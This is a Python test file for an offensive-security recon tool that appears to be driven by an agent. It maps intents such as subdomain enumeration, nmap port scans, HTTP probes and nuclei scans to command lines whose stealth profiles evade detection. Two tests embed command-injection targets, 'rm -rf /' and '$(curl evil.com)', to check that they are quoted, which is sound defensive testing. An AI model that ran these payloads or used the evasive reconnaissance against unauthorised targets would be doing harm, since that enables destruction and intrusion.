"""Tests for stealth tool catalog: maps an intent to a command line per profile."""
import pytest

from hellhound.stealth.catalog import resolve_command
from hellhound.stealth.profile import get_profile


def test_subdomain_enum_loud_uses_active_recursive() -> None:
    cmd = resolve_command(get_profile("loud"), "subdomain_enum", target="acme.com")
    assert "subfinder" in cmd
    assert "-d acme.com" in cmd
    assert "-recursive" in cmd  # loud allows recursion


def test_subdomain_enum_normal_uses_subfinder() -> None:
    cmd = resolve_command(get_profile("normal"), "subdomain_enum", target="acme.com")
    assert "subfinder" in cmd
    assert "-d acme.com" in cmd


def test_subdomain_enum_stealth_passive_only() -> None:
    cmd = resolve_command(get_profile("stealth"), "subdomain_enum", target="acme.com")
    # Passive-only: no -active flag, no zone-walk style probes
    assert "subfinder" in cmd
    assert "-active" not in cmd
    assert "-recursive" not in cmd  # stealth disables recursion
    # Restricted to passive sources only
    assert "-sources" in cmd


def test_subdomain_enum_paranoid_passive_only() -> None:
    cmd = resolve_command(get_profile("paranoid"), "subdomain_enum", target="acme.com")
    assert "subfinder" in cmd
    assert "-active" not in cmd
    assert "-sources" in cmd


def test_port_scan_uses_profile_timing() -> None:
    for profile_name, expected_timing in [
        ("loud", "-T4"),
        ("normal", "-T3"),
        ("stealth", "-T1"),
        ("paranoid", "-T0"),
    ]:
        cmd = resolve_command(get_profile(profile_name), "port_scan", target="203.0.113.5")
        assert expected_timing in cmd, f"{profile_name}: expected {expected_timing}, got {cmd}"
        assert "203.0.113.5" in cmd


def test_port_scan_includes_pn_flag_to_skip_ping() -> None:
    """Regression: smoke runs failed with "Operation not permitted" because
    nmap tried to send ICMP without CAP_NET_RAW. -Pn skips host discovery."""
    for profile_name in ("loud", "normal", "stealth", "paranoid"):
        cmd = resolve_command(get_profile(profile_name), "port_scan", target="1.2.3.4")
        assert "-Pn" in cmd, f"{profile_name}: missing -Pn flag in {cmd}"


def test_port_scan_includes_unprivileged_flag() -> None:
    """Regression for BUG-003 follow-up: the Kali nmap wrapper at /usr/bin/nmap
    auto-adds --privileged when invoked as non-root, which forces SYN scan and
    raw socket usage. Combined with cap_drop=ALL and security_opt=no-new-privileges
    in the sandbox, this fails with "Couldn't open a raw socket". --unprivileged
    forces TCP connect scan (-sT) which uses normal sockets."""
    for profile_name in ("loud", "normal", "stealth", "paranoid"):
        cmd = resolve_command(get_profile(profile_name), "port_scan", target="1.2.3.4")
        assert "--unprivileged" in cmd, f"{profile_name}: missing --unprivileged flag in {cmd}"


def test_http_probe_impersonate_uses_curl_impersonate() -> None:
    cmd = resolve_command(get_profile("stealth"), "http_probe", target="https://acme.com")
    assert "curl-impersonate" in cmd


def test_http_probe_rotating_browser_uses_realistic_ua() -> None:
    cmd = resolve_command(get_profile("normal"), "http_probe", target="https://acme.com")
    assert "Mozilla" in cmd or "AppleWebKit" in cmd  # realistic browser UA


def test_http_probe_loud_uses_tool_default() -> None:
    cmd = resolve_command(get_profile("loud"), "http_probe", target="https://acme.com")
    # tool_default → no custom UA flag
    assert "Mozilla" not in cmd
    assert "-A " not in cmd  # no User-Agent override


def test_nuclei_scan_uses_profile_rate() -> None:
    for profile_name, expected_rate in [
        ("loud", "150"),
        ("normal", "50"),
        ("stealth", "5"),
        ("paranoid", "1"),
    ]:
        cmd = resolve_command(get_profile(profile_name), "nuclei_scan", target="https://acme.com")
        assert f"-rate-limit {expected_rate}" in cmd, f"{profile_name}: missing rate {expected_rate}"


def test_unknown_intent_raises() -> None:
    with pytest.raises(KeyError, match="unknown intent"):
        resolve_command(get_profile("normal"), "weather_report", target="x")


def test_unknown_intent_lists_known_intents() -> None:
    """Error message should help the LLM/agent see what's available."""
    with pytest.raises(KeyError) as exc_info:
        resolve_command(get_profile("normal"), "wrong", target="x")
    msg = str(exc_info.value).lower()
    # All 4 known intents should appear in the message
    assert "subdomain_enum" in msg
    assert "port_scan" in msg
    assert "http_probe" in msg
    assert "nuclei_scan" in msg


def test_target_with_shell_metacharacters_is_quoted() -> None:
    """Defense-in-depth: a malicious target must NOT break out of the
    argument position even if it contains shell metacharacters. ScopeGuard
    is the authoritative gate, but the catalog must produce safe strings."""
    malicious = "acme.com; rm -rf /"
    cmd = resolve_command(get_profile("normal"), "subdomain_enum", target=malicious)
    # The malicious target appears as a single quoted argument, not as
    # two shell tokens. Critical: `; rm -rf /` is INSIDE the quotes.
    assert "'acme.com; rm -rf /'" in cmd
    # And NO unquoted `rm -rf /` token leaks out
    assert "; rm -rf /" not in cmd.replace("'acme.com; rm -rf /'", "")


def test_target_with_command_substitution_is_quoted() -> None:
    """A target containing $(...) or backticks must be inert."""
    malicious = "acme.com$(curl evil.com)"
    cmd = resolve_command(get_profile("stealth"), "http_probe", target=malicious)
    # Subshell metacharacters are inside single quotes — shell will not
    # evaluate them.
    assert "'acme.com$(curl evil.com)'" in cmd


def test_passive_sources_include_standard_set() -> None:
    """Stealth/paranoid passive recon should cover at least the standard
    public sources: CT logs, Wayback, AlienVault."""
    cmd = resolve_command(get_profile("stealth"), "subdomain_enum", target="acme.com")
    assert "crtsh" in cmd
    assert "waybackarchive" in cmd
    assert "alienvault" in cmd
